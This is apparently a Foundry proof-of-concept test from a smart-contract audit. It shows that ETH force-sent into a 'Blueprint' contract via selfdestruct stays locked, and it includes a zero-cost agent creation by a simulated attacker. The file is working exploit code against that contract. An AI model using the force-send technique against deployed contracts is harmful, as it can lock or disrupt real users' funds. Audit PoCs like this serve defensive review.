// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract ForceSend_444_L04_r3 {
    constructor() payable {}

    function boom(address payable target) external {
        selfdestruct(target);
    }
}

contract Exploit_444_L04_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Force ETH into Blueprint (no receive/fallback exists)
        ForceSend_444_L04_r3 fs = new ForceSend_444_L04_r3{value: 1 ether}();
        fs.boom(payable(address(blueprint)));
        assertEq(address(blueprint).balance, 1 ether, "ETH not received");

        // Admin configures payment token with zero create/update cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        // Attacker performs a normal zero-cost agent creation
        address attacker = address(0xA77AC);
        _attacker(attacker);
        _protocol(address(blueprint));
        mockToken.mint(attacker, 100e18);

        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        bytes32 pid = keccak256("project-l04");
        blueprint.createAgentWithToken(pid, "base64Proposal", address(0), "serverURL", address(mockToken));
        vm.stopPrank();

        // No function can release the pre-existing ETH balance: funds remain locked
        assertEq(address(blueprint).balance, 1 ether, "funds released");
    }
}
